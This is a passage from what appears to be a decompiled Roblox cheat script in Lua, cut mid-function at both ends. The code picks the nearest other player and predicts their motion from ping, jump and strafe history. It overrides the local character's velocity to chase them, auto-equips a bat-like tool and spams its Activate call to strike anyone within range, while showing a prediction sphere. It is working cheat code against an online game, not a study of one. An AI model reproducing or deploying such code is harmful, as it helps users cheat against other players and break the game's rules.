            local w13 = w3.CFrame.LookVector
            local w14 = Vector3.new(w13.X, 0, w13.Z)
            if w14.Magnitude < 0.01 then
                w14 = w11
            end
            local w15 = math.atan2(w14.Unit:Cross(w11.Unit).Y, w14.Unit:Dot(w11.Unit))
            local w16 = math.clamp(w15 * 55, -36, 36)
            v84.angV.AngularVelocity = Vector3.new(w12.X, w16, w12.Z)
        else
            v84.angV.AngularVelocity = w12
        end
        local w13 = tonumber(v84.speed) or 58
        if ((w13 ~= w13) or (w13 <= 0)) or (w13 == math.huge) then
            w13 = 58
        end
        v84.intended = (((w11.Magnitude > 0.1) and (w11.Unit * w13)) or Vector3.zero) + (((math.abs(w10.Y) > 0.8) and Vector3.new(0, math.clamp(w10.Y * 6, -20, 45), 0)) or Vector3.new(0, -2, 0))
        w3.Velocity = v84.intended
        if w11.Magnitude > 0.5 then
            pcall(function() -- [fn_2_335_2]
                w2:Move(w11.Unit, false)
            end)
        end
        if (w6 <= v77) and ((tick() - v84.lastSwing) >= v78) then
            local w14 = w1:FindFirstChildOfClass("Tool")
            if not v89(w14) then
                w14 = v90()
            end
            if w14 then
                if w14.Parent ~= w1 then
                    pcall(function() -- [fn_2_335_3]
                        w2:EquipTool(w14)
                    end)
                end
                v84.lastSwing = tick()
                pcall(function() -- [fn_2_335_4]
                    w3.CFrame = CFrame.new(w3.Position, Vector3.new(w9.X, w3.Position.Y, w9.Z))
                end)
                if (w6 <= ((v82 or 7.5) + 4)) and (w11.Magnitude > 0.05) then
                    local w15 = math.clamp(w6 - 2.2, 0, 4.5)
                    pcall(function() -- [fn_2_335_5]
                        w3.CFrame = w3.CFrame + ((w11.Unit * w15) * 0.55)
                    end)
                end
                if w11.Magnitude > 0.05 then
                    local w15 = w11.Unit * (v81 or 55)
                    local w16 = math.clamp(w10.Y * 5, -14, 28)
                    w3.AssemblyLinearVelocity = Vector3.new(w15.X, w16, w15.Z)
                    w3.Velocity = Vector3.new(w15.X, w16, w15.Z)
                end
                task.spawn(function() -- [fn_2_335_6]
                    local x1
                    local x2
                    local x3
                    local x4
                    for x1 = 1, v79 or 14 do
                        pcall(function() -- [fn_2_335_6_1]
                            w14:Activate()
                        end)
                    end
                    task.wait(0.02)
                    local x1
                    local x2
                    local x3
                    local x4
                    for x1 = 1, 8 do
                        pcall(function() -- [fn_2_335_6_2]
                            w14:Activate()
                        end)
                    end
                    if v84.target and v84.target.Parent then
                        local x1 = (v84.target.Position - w3.Position).Magnitude
                        if x1 <= 12 then
                            task.wait(0.015)
                            local x2
                            local x3
                            local x4
                            local x5
                            for x2 = 1, 6 do
                                pcall(function() -- [fn_2_335_6_3]
                                    w14:Activate()
                                end)
                            end
                        end
                    end
                end)
            end
        end
    end
    local v100 = function() -- [fn_2_336]
        if not v84.on then
            return
        end
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if not w2 then
            return
        end
        local w3 = w2.Velocity
        if (math.abs(w3.X) > 350) or (math.abs(w3.Z) > 350) then
            w2.Velocity = v84.intended
        end
        v91(w2)
    end
    local v101 = {speed = 55}
    local v102 = {}
    local v103 = function() -- [fn_2_337]
        return v84.on and (v84.runMode == "V2")
    end
    local v104 = function() -- [fn_2_338]
        local w1 = v73:FindFirstChildOfClass("Backpack")
        return (w1 and w1:GetChildren()) or {}
    end
    local v105 = 0
    (function() -- [fn_2_339]
        local w1 = game:GetService("Stats")
        local w2 = {predictionSphere = nil, targetPlayer = nil, lastTargetPos = nil, targetVelocity = Vector3.new(0, 0, 0), smoothedVelocity = Vector3.new(0, 0, 0), velocityHistory = {}, MAX_HISTORY = 8, airborneTime = 0, lastActivationTime = 0, highYVelocityTime = 0, pingHistory = {}, currentPing = 0.1, accelerationHistory = {}, MAX_ACCEL_HISTORY = 4, lastDirectionChangeTime = 0, previousDirection = nil, wasAirborne = false, aerialVelocityHistory = {}, MAX_AERIAL_HISTORY = 6, aerialSmoothVelocity = Vector3.new(0, 0, 0), lastYVelocity = 0, peakHeight = 0, groundHeight = 0, lastJumpTime = 0, isMultiJumping = false, verticalVelocityHistory = {}, MAX_VERTICAL_HISTORY = 5, lastGroundedPosition = nil, realPingMs = 0}
        local w3 = {FOLLOW_SPEED = 55, ACTIVATE_DISTANCE = 13, MIN_FOLLOW_DISTANCE = 1, PREDICTION_TIME = 0.22, PREDICT_AHEAD = 3, JUMP_SPEED_BOOST = 1.5, JUMP_THRESHOLD = 8, MAX_SPEED = 59, ACTIVATION_DELAY = 0.2, AIRBORNE_THRESHOLD = 0.15, FLOAT_Y_THRESHOLD = 3, FALLING_THRESHOLD = -8, RISING_THRESHOLD = 8, VERTICAL_OFFSET_MULTIPLIER = 0.15, JUMPBOOST_Y_THRESHOLD = 35, EXTREME_JUMPBOOST_THRESHOLD = 50, JUMPBOOST_SUSTAINED_TIME = 0.15, MAX_VELOCITY_CHANGE = 150, VELOCITY_SMOOTHING = 0.2, MAX_HORIZONTAL_VELOCITY = 80, ERRATIC_MOVEMENT_THRESHOLD = 3, SERVER_TICKRATE = 1 / 60, PING_SAMPLE_SIZE = 10, MIN_PING_COMPENSATION = 0.03, MAX_PING_COMPENSATION = 0.25, ACCELERATION_PREDICTION_WEIGHT = 0.3, DIRECTION_CHANGE_DETECTION_TIME = 0.12, QUICK_DIRECTION_CHANGE_MULTIPLIER = 1.5, GRAVITY = 196.2, AIR_CONTROL_FACTOR = 0.8, AERIAL_VELOCITY_DECAY = 0.95, AERIAL_DIRECTION_CHANGE_WEIGHT = 0.6, MIN_AIRBORNE_TIME = 0.08, AERIAL_SMOOTHING = 0.15, PEAK_JUMP_THRESHOLD = 3, AERIAL_PREDICTION_BOOST = 1.2, STRAFE_DETECTION_THRESHOLD = 0.7, HIGH_JUMP_THRESHOLD = 20, FALLING_SPEED_THRESHOLD = -15, GRAVITY_PREDICTION_WEIGHT = 1, MULTI_JUMP_DETECTION_WINDOW = 0.2, UPWARD_VELOCITY_RESET_THRESHOLD = 10, VERTICAL_POSITION_LEAD = 2.5, FALLING_VERTICAL_LEAD = 3.5, SPHERE_SMOOTH_SPEED = 15}
        local w4 = w3
        local w5 = w2
        local w6 = function() -- [fn_2_339_1]
            local x1 = w5.realPingMs / 1000
            table.insert(w5.pingHistory, x1)
            if (#w5.pingHistory) > w4.PING_SAMPLE_SIZE then
                table.remove(w5.pingHistory, 1)
            end
            local x2 = 0
            for x6, x7 in ipairs(w5.pingHistory) do
                x2 = x2 + x7
            end
            w5.currentPing = x2 / (#w5.pingHistory)
            w5.currentPing = math.clamp(w5.currentPing, w4.MIN_PING_COMPENSATION, w4.MAX_PING_COMPENSATION)
        end
        local w7 = function() -- [fn_2_339_2]
            local x1 = v73.Character
            if not x1 then
                return nil
            end
            local x2 = x1:FindFirstChild("HumanoidRootPart")
            if not x2 then
                return nil
            end
            local x3 = x2.Position
            local x4 = math.huge
            local x5 = nil
            for x9, x10 in ipairs(v1:GetPlayers()) do
                if not ((x10 ~= v73) and x10.Character) then
                    continue
                end
                local x11 = x10.Character:FindFirstChild("HumanoidRootPart")
                if x11 then
                    local x12 = (x3 - x11.Position).Magnitude
                    if x12 < x4 then
                        x4 = x12
                        x5 = x10
                    end
                end
            end
            return x5
        end
        local w8 = function() -- [fn_2_339_3]
            if (#w5.velocityHistory) == 0 then
                return Vector3.new(0, 0, 0)
            end
            local x1 = Vector3.new(0, 0, 0)
            for x5, x6 in ipairs(w5.velocityHistory) do
                x1 = x1 + x6
            end
            return x1 / (#w5.velocityHistory)
        end
        local w9 = function() -- [fn_2_339_4]
            if (#w5.accelerationHistory) == 0 then
                return Vector3.new(0, 0, 0)
            end
            local x1 = Vector3.new(0, 0, 0)
            for x5, x6 in ipairs(w5.accelerationHistory) do
                x1 = x1 + x6
            end
            return x1 / (#w5.accelerationHistory)
        end
        local w10 = function() -- [fn_2_339_5]
            if (#w5.aerialVelocityHistory) == 0 then
                return Vector3.new(0, 0, 0)
            end
            local x1 = Vector3.new(0, 0, 0)
            for x5, x6 in ipairs(w5.aerialVelocityHistory) do
                x1 = x1 + Vector3.new(x6.X, 0, x6.Z)
            end
            return x1 / (#w5.aerialVelocityHistory)
        end
        local w11 = function() -- [fn_2_339_6]
            if (#w5.verticalVelocityHistory) == 0 then
                return 0
            end
            local x1 = 0
            for x5, x6 in ipairs(w5.verticalVelocityHistory) do
                x1 = x1 + x6
            end
            return x1 / (#w5.verticalVelocityHistory)
        end
        local w12 = function(c1, c2) -- [fn_2_339_7]
            local x3 = tick()
            if (w5.lastYVelocity < (-5)) and (c1 > w4.UPWARD_VELOCITY_RESET_THRESHOLD) then
                if (x3 - w5.lastJumpTime) < w4.MULTI_JUMP_DETECTION_WINDOW then
                    return true
                end
                w5.lastJumpTime = x3
                return true
            end
            return false
        end
        local w13 = function(c1, c2) -- [fn_2_339_8]
            return ((c1.Y - w5.groundHeight) > w4.HIGH_JUMP_THRESHOLD) and (c2 < w4.FALLING_SPEED_THRESHOLD)
        end
        local w14 = function() -- [fn_2_339_9]
            if (#w5.aerialVelocityHistory) < 3 then
                return false
            end
            local x1 = 0
            local x2
            local x3
            local x4
            local x5
            for x2 = 2, #w5.aerialVelocityHistory do
                local x6 = Vector3.new(w5.aerialVelocityHistory[x2 - 1].X, 0, w5.aerialVelocityHistory[x2 - 1].Z)
                local x7 = Vector3.new(w5.aerialVelocityHistory[x2].X, 0, w5.aerialVelocityHistory[x2].Z)
                if not ((x6.Magnitude > 3) and (x7.Magnitude > 3)) then
                    continue
                end
                if x6.Unit:Dot(x7.Unit) < w4.STRAFE_DETECTION_THRESHOLD then
                    x1 = x1 + 1
                end
            end
            return x1 >= 2
        end
        local w15 = function(c1) -- [fn_2_339_10]
            local x2 = Vector3.new(c1.X, 0, c1.Z)
            if x2.Magnitude < 5 then
                return false
            end
            if w5.previousDirection then
                local x3 = w5.previousDirection:Dot(x2.Unit)
                if x3 < 0.5 then
                    local x4 = tick()
                    if (x4 - w5.lastDirectionChangeTime) < w4.DIRECTION_CHANGE_DETECTION_TIME then
                        w5.previousDirection = x2.Unit
                        w5.lastDirectionChangeTime = x4
                        return true
                    end
                    w5.lastDirectionChangeTime = x4
                end
            end
            w5.previousDirection = x2.Unit
            return false
        end
        local w16 = function() -- [fn_2_339_11]
            if (#w5.velocityHistory) < 3 then
                return false
            end
            local x1 = 0
            local x2
            local x3
            local x4
            local x5
            for x2 = 2, #w5.velocityHistory do
                local x6 = Vector3.new(w5.velocityHistory[x2 - 1].X, 0, w5.velocityHistory[x2 - 1].Z)
                local x7 = Vector3.new(w5.velocityHistory[x2].X, 0, w5.velocityHistory[x2].Z)
                if not ((x6.Magnitude > 5) and (x7.Magnitude > 5)) then
                    continue
                end
                if x6.Unit:Dot(x7.Unit) < 0.3 then
                    x1 = x1 + 1
                end
            end
            return x1 >= w4.ERRATIC_MOVEMENT_THRESHOLD
        end
        local w17 = function() -- [fn_2_339_12]
            if (#w5.velocityHistory) < 3 then
                return false
            end
            local x1 = 0
            local x2
            local x3
            local x4
            local x5
            for x2 = 2, #w5.velocityHistory do
                if not (math.abs(w5.velocityHistory[x2].Y - w5.velocityHistory[x2 - 1].Y) > 15) then
                    continue
                end
                x1 = x1 + 1
            end
            return x1 >= 2
        end
        local w18 = function() -- [fn_2_339_13]
            return (math.abs(w5.targetVelocity.Y) > w4.JUMPBOOST_Y_THRESHOLD) and (w5.highYVelocityTime > w4.JUMPBOOST_SUSTAINED_TIME)
        end
        local w19 = function() -- [fn_2_339_14]
            return math.abs(w5.targetVelocity.Y) > w4.EXTREME_JUMPBOOST_THRESHOLD
        end
        local w20 = function() -- [fn_2_339_15]
            return (w5.airborneTime > w4.AIRBORNE_THRESHOLD) and (math.abs(w5.targetVelocity.Y) > w4.FLOAT_Y_THRESHOLD)
        end
        local w21 = function(c1) -- [fn_2_339_16]
            local x2 = RaycastParams.new()
            x2.FilterType = Enum.RaycastFilterType.Exclude
            x2.FilterDescendantsInstances = {w5.targetPlayer.Character, v73.Character}
            local x3 = workspace:Raycast(c1.Position, Vector3.new(0, -100, 0), x2)
            if x3 then
                w5.groundHeight = x3.Position.Y
                return false
            end
            return true
        end
        local w22 = function(c1, c2, c3) -- [fn_2_339_17]
            local x4 = c1 - c2
            if x4.Magnitude > c3 then
                return c2 + (x4.Unit * c3)
            end
            return c1
        end
        local w23 = function(c1, c2, c3) -- [fn_2_339_18]
            return c1:Lerp(c2, c3)
        end
        local w24 = function(c1, c2, c3, c4, c5, c6) -- [fn_2_339_19]
            local x7 = Vector3.new(c2.X, 0, c2.Z)
            local x8 = c2.Y
            if c4 then
                local x9 = w10()
                x7 = Vector3.new(x9.X, 0, x9.Z) * w4.AIR_CONTROL_FACTOR
            else
                x7 = x7 * w4.AIR_CONTROL_FACTOR
            end
            x7 = x7 * w4.AERIAL_VELOCITY_DECAY
            local x9 = w4.GRAVITY * w4.GRAVITY_PREDICTION_WEIGHT
            if c6 then
                x9 = x9 * 0.3
                x8 = x8 * 0.9
            end
            local x10 = nil
            if c5 then
                x10 = ((x8 * c3) - ((((0.5 * x9) * 1.2) * c3) * c3)) - (w4.FALLING_VERTICAL_LEAD * c3)
            else
                x10 = (x8 * c3) - (((0.5 * x9) * c3) * c3)
            end
            if (x8 > w4.RISING_THRESHOLD) and (not c6) then
                x10 = x10 + (w4.VERTICAL_POSITION_LEAD * c3)
            end
            return (c1 + (x7 * c3)) + Vector3.new(0, x10, 0)
        end
        local w25 = function(c1, c2, c3, c4, c5, c6, c7, c8, c9) -- [fn_2_339_20]
            local x10 = c4 + w4.SERVER_TICKRATE
            if c5 then
                x10 = x10 * w4.QUICK_DIRECTION_CHANGE_MULTIPLIER
            end
            if c6 then
                return w24(c1, c2, x10, c7, c8, c9)
            end
            local x11 = c1 + (c2 * x10)
            if c3.Magnitude > 1 then
                x11 = x11 + ((c3 * w4.ACCELERATION_PREDICTION_WEIGHT) * ((x10 * x10) * 0.5))
            end
            return x11
        end
        local w26 = function() -- [fn_2_339_21]
            if w5.predictionSphere then
                w5.predictionSphere:Destroy()
            end
            w5.predictionSphere = Instance.new("Part")
            w5.predictionSphere.Name = "PredictionSphere"
            w5.predictionSphere.Shape = Enum.PartType.Ball
            w5.predictionSphere.Size = Vector3.new(2, 2, 2)
            w5.predictionSphere.Anchored = true
            w5.predictionSphere.CanCollide = false
            w5.predictionSphere.Material = Enum.Material.Neon
            local x1 = Color3.fromRGB(0, 120, 240)
            local x2 = Color3.fromRGB(245, 248, 255)
            w5.predictionSphere.Color = x1
            w5.predictionSphere.Transparency = 0.4
            local x3 = Instance.new("PointLight")
            x3.Color = x1
            x3.Range = 8
            x3.Brightness = 2
            x3.Parent = w5.predictionSphere
            local x4 = Instance.new("Highlight")
            x4.FillTransparency = 1
            x4.OutlineColor = x2
            x4.OutlineTransparency = 0
            x4.Parent = w5.predictionSphere
            w5.predictionSphere.Parent = workspace
            return w5.predictionSphere
        end
        local w27 = function(c1, c2) -- [fn_2_339_22]
            if not w5.predictionSphere then
                return
            end
            local x3 = math.min(1, c2 * w4.SPHERE_SMOOTH_SPEED)
            w5.predictionSphere.CFrame = w5.predictionSphere.CFrame:Lerp(CFrame.new(c1), x3)
        end
        local w28 = function(c1, c2) -- [fn_2_339_23]
            if not c2 then
                return
            end
            if c1.Magnitude < 0.01 then
                return
            end
            local x3 = c2.CFrame.LookVector
            local x4 = c1.Unit
            local x5 = x3:Cross(x4)
            local x6 = math.asin(math.clamp(x5.Magnitude, -1, 1))
            if x5.Magnitude > 0.01 then
                local x7 = 80
                c2.AssemblyAngularVelocity = (x5.Unit * x6) * x7
            else
                c2.AssemblyAngularVelocity = Vector3.zero
            end
        end
        local w29 = nil
        local w30 = function() -- [fn_2_339_24]
            local x1 = v73.Character
            if x1 then
                local x2 = x1:FindFirstChildOfClass("Tool")
                if x2 then
                    return x2
                end
                for x6, x7 in ipairs(v104()) do
                    if not (x7:IsA("Tool") and x7.Name:lower():find("bat")) then
                        continue
                    end
                    return x7
                end
                for x6, x7 in ipairs(v104()) do
                    if not (x7:IsA("Tool")) then
                        continue
                    end
                    return x7
                end
            end
            return nil
        end
        local w31 = function(c1) -- [fn_2_339_25]
            local x2 = c1:FindFirstChildOfClass("Humanoid")
            local x3 = c1:FindFirstChild("HumanoidRootPart")
            if (not x2) or (not x3) then
                return
            end
            x2.AutoRotate = false
            local x4 = w30()
            if x4 and (x4.Parent ~= c1) then
                x2:EquipTool(x4)
            end
            if not w5.predictionSphere then
                w26()
            end
            if w29 then
                w29:Disconnect()
            end
            w29 = v72.RenderStepped:Connect(function(d1) -- [fn_2_339_25_1]
                if not v103() then
                    if w29 then
                        w29:Disconnect()
                        w29 = nil
                    end
                    return
                end
                if v96() then
                    v102.abort()
                    return
                end
                if (x2.Health <= 0) or x2.PlatformStand then
                    return
                end
                local y2 = v46.DropBR
                if (y2 and y2.get) and y2.get() then
                    return
                end
                local y3 = _G.__abatV2MarkedPosition
                if y3 then
                    local y4 = y3 - x3.Position
                    if w5.predictionSphere then
                        w5.predictionSphere.Transparency = 0.4
                    end
                    if y4.Magnitude > 0.1 then
                        w28(y4, x3)
                    end
                    if y4.Magnitude > w4.MIN_FOLLOW_DISTANCE then
                        local y5 = tonumber(v101.speed) or w4.FOLLOW_SPEED
                        x3.AssemblyLinearVelocity = y4.Unit * math.clamp(y5, 1, 120)
                    else
                        x3.AssemblyLinearVelocity = Vector3.zero
                    end
                    return
                end
                w5.targetPlayer = w7()
                if (not w5.targetPlayer) or (not w5.targetPlayer.Character) then
                    if w5.predictionSphere then
                        w5.predictionSphere.Transparency = 0.4
                    end
                    w5.targetPlayer = nil
                    w5.lastTargetPos = nil
                    w5.targetVelocity = Vector3.zero
                    w5.smoothedVelocity = Vector3.zero
                    w5.velocityHistory = {}
                    w5.accelerationHistory = {}
                    w5.aerialVelocityHistory = {}
                    w5.verticalVelocityHistory = {}
                    w5.aerialSmoothVelocity = Vector3.zero
                    w5.airborneTime = 0
                    w5.highYVelocityTime = 0
                    w5.previousDirection = nil
                    w5.wasAirborne = false
                    w5.lastYVelocity = 0
                    w5.peakHeight = 0
                    w5.isMultiJumping = false
                    return
                end
                local y4 = w5.targetPlayer.Character:FindFirstChild("HumanoidRootPart")
                if not y4 then
                    if w5.predictionSphere then
                        w5.predictionSphere.Transparency = 0.4
                    end
                    return
                end
                if w5.predictionSphere then
                    w5.predictionSphere.Transparency = 0.4
                end
                local y5 = y4.Position
                local y6 = x3.Position
                if w5.lastTargetPos then
                    local y7 = y5 - w5.lastTargetPos
                    local y8 = y7 / d1
                    y8 = w22(y8, w5.targetVelocity, w4.MAX_VELOCITY_CHANGE)
                    local y9 = Vector3.new(y8.X, 0, y8.Z)
                    if y9.Magnitude > w4.MAX_HORIZONTAL_VELOCITY then
                        y9 = y9.Unit * w4.MAX_HORIZONTAL_VELOCITY
                        y8 = Vector3.new(y9.X, y8.Y, y9.Z)
                    end
                    local y10 = (y8 - w5.targetVelocity) / d1
                    table.insert(w5.accelerationHistory, y10)
                    if (#w5.accelerationHistory) > w5.MAX_ACCEL_HISTORY then
                        table.remove(w5.accelerationHistory, 1)
                    end
                    table.insert(w5.verticalVelocityHistory, y8.Y)
                    if (#w5.verticalVelocityHistory) > w5.MAX_VERTICAL_HISTORY then
                        table.remove(w5.verticalVelocityHistory, 1)
                    end
                    w5.targetVelocity = y8
                    w5.smoothedVelocity = w23(w5.smoothedVelocity, w5.targetVelocity, w4.VELOCITY_SMOOTHING)
                    table.insert(w5.velocityHistory, w5.targetVelocity)
                    if (#w5.velocityHistory) > w5.MAX_HISTORY then
                        table.remove(w5.velocityHistory, 1)
                    end
                end
                w5.lastTargetPos = y5
                if math.abs(w5.targetVelocity.Y) > w4.JUMPBOOST_Y_THRESHOLD then
                    w5.highYVelocityTime = w5.highYVelocityTime + d1
                else
                    w5.highYVelocityTime = 0
                end
                local y7 = w21(y4)
                if y7 then
                    w5.airborneTime = w5.airborneTime + d1
                    if y5.Y > w5.peakHeight then
                        w5.peakHeight = y5.Y
                    end
                    if w5.airborneTime >= w4.MIN_AIRBORNE_TIME then
                        table.insert(w5.aerialVelocityHistory, w5.targetVelocity)
                        if (#w5.aerialVelocityHistory) > w5.MAX_AERIAL_HISTORY then
                            table.remove(w5.aerialVelocityHistory, 1)
                        end
                        w5.aerialSmoothVelocity = w23(w5.aerialSmoothVelocity, w5.targetVelocity, w4.AERIAL_SMOOTHING)
                    end
                    w5.wasAirborne = true
                else
                    w5.airborneTime = 0
                    w5.wasAirborne = false
                    w5.aerialVelocityHistory = {}
                    w5.aerialSmoothVelocity = Vector3.zero
                    w5.lastGroundedPosition = y5
                    w5.peakHeight = 0
                end
                local y8 = math.abs(w5.targetVelocity.Y) > w4.JUMP_THRESHOLD
                local y9 = w17()
                local y10 = w20()
                local y11 = w18()
                local y12 = w19()
                local y13 = w16()
                local y14 = w8()
                local y15 = w9()
                local y16 = w15(w5.targetVelocity)
                local y17 = w14()
                local y18 = y7 and (w5.airborneTime >= w4.MIN_AIRBORNE_TIME)
                local y19 = w5.lastYVelocity > w4.RISING_THRESHOLD
                w5.isMultiJumping = w12(w5.targetVelocity.Y, y19)
                local y20 = w13(y5, w5.targetVelocity.Y)
                local y21 = w11()
                w5.lastYVelocity = w5.targetVelocity.Y
                local y22 = w5.targetVelocity
                local y23 = y15
                local y24 = false
                if y12 then
                    y24 = true
                    y22 = Vector3.new(y14.X, 0, y14.Z)
                    y23 = Vector3.zero
                elseif y11 then
                    local y25 = Vector3.new(y14.X, 0, y14.Z)
                    y22 = Vector3.new(y25.X, w5.targetVelocity.Y * 0.15, y25.Z)
                    y23 = Vector3.new(y15.X, 0, y15.Z)
                elseif y9 or y10 then
                    local y25 = Vector3.new(y14.X, 0, y14.Z)
                    y22 = Vector3.new(y25.X, w5.targetVelocity.Y * 0.5, y25.Z)
                    y23 = Vector3.new(y15.X * 0.5, 0, y15.Z * 0.5)
                elseif y18 and y17 then
                    local y25 = w10()
                    y22 = Vector3.new((w5.aerialSmoothVelocity.X * w4.AERIAL_DIRECTION_CHANGE_WEIGHT) + (y25.X * (1 - w4.AERIAL_DIRECTION_CHANGE_WEIGHT)), y21, (w5.aerialSmoothVelocity.Z * w4.AERIAL_DIRECTION_CHANGE_WEIGHT) + (y25.Z * (1 - w4.AERIAL_DIRECTION_CHANGE_WEIGHT)))
                    y23 = Vector3.new(y15.X * 0.3, 0, y15.Z * 0.3)
                elseif y18 then
                    y22 = Vector3.new(w5.aerialSmoothVelocity.X, y21, w5.aerialSmoothVelocity.Z)
                    y23 = Vector3.zero
                elseif y13 then
                    y22 = Vector3.new(w5.smoothedVelocity.X, w5.targetVelocity.Y, w5.smoothedVelocity.Z)
                    y23 = Vector3.new(y15.X * 0.7, 0, y15.Z * 0.7)
                end
                local y25 = nil
                if y24 then
                    y25 = y5
                else
                    y25 = w25(y5, y22, y23, w5.currentPing, y16, y18, y17, y20, w5.isMultiJumping)
                end
                local y26 = w4.PREDICTION_TIME * 1.1
                if y13 then
                    y26 = y26 * 0.6
                elseif y16 then
                    y26 = y26 * 1.2
                elseif y18 and y17 then
                    y26 = y26 * 0.7
                elseif y18 and y20 then
                    y26 = y26 * 1.3
                elseif y18 then
                    y26 = y26 * 0.85
                end
                local y27 = nil
                if y18 then
                    y27 = w24(y25, y22, y26, y17, y20, w5.isMultiJumping)
                else
                    y27 = y25 + (y22 * y26)
                end
                local y28 = Vector3.new(0, 0, 0)
                if (((not y18) and (not y12)) and (not y11)) and (not y9) then
                    if w5.targetVelocity.Y < w4.FALLING_THRESHOLD then
                        y28 = Vector3.new(0, w5.targetVelocity.Y * w4.VERTICAL_OFFSET_MULTIPLIER, 0)
                    elseif w5.targetVelocity.Y > w4.RISING_THRESHOLD then
                        y28 = Vector3.new(0, w5.targetVelocity.Y * w4.VERTICAL_OFFSET_MULTIPLIER, 0)
                    end
                end
                y27 = y27 + y28
                local y29 = Vector3.new(0, 0, 0)
                local y30 = Vector3.new(y22.X, 0, y22.Z)
                if (y30.Magnitude > 1) and (not y24) then
                    y29 = y30.Unit * w4.PREDICT_AHEAD
                end
                local y31 = y27 + y29
                w27(y31, d1)
                local y32 = y31 - y6
                if y32.Magnitude > 0.1 then
                    w28(y32, x3)
                end
                local y33 = (y5 - y6).Magnitude
                if y33 <= w4.ACTIVATE_DISTANCE then
                    local y34 = tick()
                    if (y34 - w5.lastActivationTime) >= 0.3 then
                        if y24 or (y13 and (not y18)) then
                            y31 = y25
                        elseif y18 then
                            y31 = w24(y25, y22, w4.ACTIVATION_DELAY, y17, y20, w5.isMultiJumping)
                        else
                            y31 = y25 + (y22 * w4.ACTIVATION_DELAY)
                        end
                        local y35 = c1:FindFirstChildOfClass("Tool")
                        if y35 then
                            y35:Activate()
                        end
                        w5.lastActivationTime = y34
                    end
                end
                local y34 = y31 - y6
                if y34.Magnitude > w4.MIN_FOLLOW_DISTANCE then
                    local y35 = y34.Unit
                    local y36 = tonumber(v101.speed) or w4.FOLLOW_SPEED
                    y36 = math.clamp(y36, 1, 120)
                    x3.AssemblyLinearVelocity = y35 * y36
                else
                    x3.AssemblyLinearVelocity = Vector3.new(0, x3.AssemblyLinearVelocity.Y * 0.5, 0)
                end
            end)
        end
        local w32 = function() -- [fn_2_339_26]
            if w29 then
                w29:Disconnect()
                w29 = nil
            end
            if w5.predictionSphere then
                w5.predictionSphere:Destroy()
                w5.predictionSphere = nil
            end
            local x1 = v73.Character
            if x1 then
                local x2 = x1:FindFirstChildOfClass("Humanoid")
                if x2 then
                    x2.AutoRotate = true
                end
                local x3 = x1:FindFirstChild("HumanoidRootPart")
                if x3 then
                    x3.AssemblyAngularVelocity = Vector3.zero
                end
            end
            w5.targetPlayer = nil
            w5.lastTargetPos = nil
            w5.targetVelocity = Vector3.zero
            w5.smoothedVelocity = Vector3.zero
            w5.velocityHistory = {}
            w5.accelerationHistory = {}
            w5.aerialVelocityHistory = {}
            w5.verticalVelocityHistory = {}
            w5.aerialSmoothVelocity = Vector3.zero
            w5.airborneTime = 0
            w5.highYVelocityTime = 0
            w5.previousDirection = nil
            w5.wasAirborne = false
            w5.lastYVelocity = 0
            w5.peakHeight = 0
            w5.groundHeight = 0
            w5.isMultiJumping = false
            w5.lastActivationTime = 0
        end
        local w33 = function(c1) -- [fn_2_339_27]
            task.spawn(function() -- [fn_2_339_27_1]
                while c1 == v105 do
                    pcall(function() -- [fn_2_339_27_1_1]
                        local z1, z2 = pcall(function() -- [fn_2_339_27_1_1_1]
                            return v73:GetNetworkPing() * 1000
                        end)
                        if (z1 and (type(z2) == "number")) and (z2 > 0) then
                            w5.realPingMs = z2
                            return
                        end
                        local z3, z4 = pcall(function() -- [fn_2_339_27_1_1_2]
                            return w1.Network.ServerStatsItem["Data Ping"]:GetValue()
                        end)
                        if z3 and (type(z4) == "number") then
                            w5.realPingMs = math.floor(z4)
                        end
                    end)
                    task.wait(0.5)
                end
            end)
            task.spawn(function() -- [fn_2_339_27_2]
                while c1 == v105 do
                    task.wait(0.5)
                    pcall(w6)
                end
            end)
        end
        v102.start = function(c1) -- [fn_2_339_28]
            v105 = v105 + 1
            w33(v105)
            w31(c1)
        end
        v102.stop = function() -- [fn_2_339_29]
            v105 = v105 + 1
            w32()
        end
        v102.abort = function() -- [fn_2_339_30]
            if v84.on and (v84.runMode == "V2") then
                v97()
                v88(false)
            end
        end
    end)()
    local v106 = function() -- [fn_2_340]
        if v84.on then
            return
        end
        for w4, w5 in ipairs(v83) do
            local w6 = v46[w5]
            if not ((w6 and w6.get) and w6.get()) then
                continue
            end
            pcall(w6.set, false)
        end
        v84.on = true
        v84.equipped = false
        v84.target = nil
        v84.intended = Vector3.zero
        v84.lastSwing = 0
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChildOfClass("Humanoid")
        local w3 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if w2 and (v84.prevAutoRotate == nil) then
            v84.prevAutoRotate = w2.AutoRotate
        end
        if w3 then
            v91(w3)
            v92(w3)
        end
        v85 = v72.Heartbeat:Connect(v99)
        v86 = v72.RenderStepped:Connect(v100)
        v87 = v73.CharacterAdded:Connect(function(c1) -- [fn_2_340_1]
            task.wait(0.5)
            v84.equipped = false
            v84.target = nil
            if v84.on then
                local x2 = c1:WaitForChild("HumanoidRootPart", 5)
                if x2 then
                    v91(x2)
                    v92(x2)
                end
            end
        end)
    end
    v98 = function() -- [fn_2_341]
        if not v84.on then
            return
        end
        v84.on = false
        if v85 then
            v85:Disconnect()
            v85 = nil
        end
        if v86 then
            v86:Disconnect()
            v86 = nil
        end
        if v87 then
            v87:Disconnect()
            v87 = nil
        end
        v84.equipped = false
        v84.target = nil
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        local w3 = w1 and w1:FindFirstChildOfClass("Humanoid")
        if w2 then
            pcall(function() -- [fn_2_341_1]
                w2.Velocity = w2.Velocity * 0.3
            end)
        end
        if w2 then
            pcall(function() -- [fn_2_341_2]
                local x1 = w2.CFrame.LookVector
                local x2 = Vector3.new(x1.X, 0, x1.Z)
                if x2.Magnitude > 0.01 then
                    w2.CFrame = CFrame.lookAt(w2.Position, w2.Position + x2)
                end
            end)
        end
        if w3 then
            w3.AutoRotate = ((v84.prevAutoRotate == nil) and true) or v84.prevAutoRotate
            w3.PlatformStand = false
            pcall(function() -- [fn_2_341_3]
                w3:ChangeState(Enum.HumanoidStateType.Running)
            end)
        end
        v84.prevAutoRotate = nil
        if v84.angV then
            pcall(function() -- [fn_2_341_4]
                v84.angV.AngularVelocity = Vector3.zero
            end)
        end
        v93()
        if w2 then
            local w4 = w2:FindFirstChild(v74)
            if w4 then
                w4:Destroy()
            end
            local w5 = w2:FindFirstChild(v75)
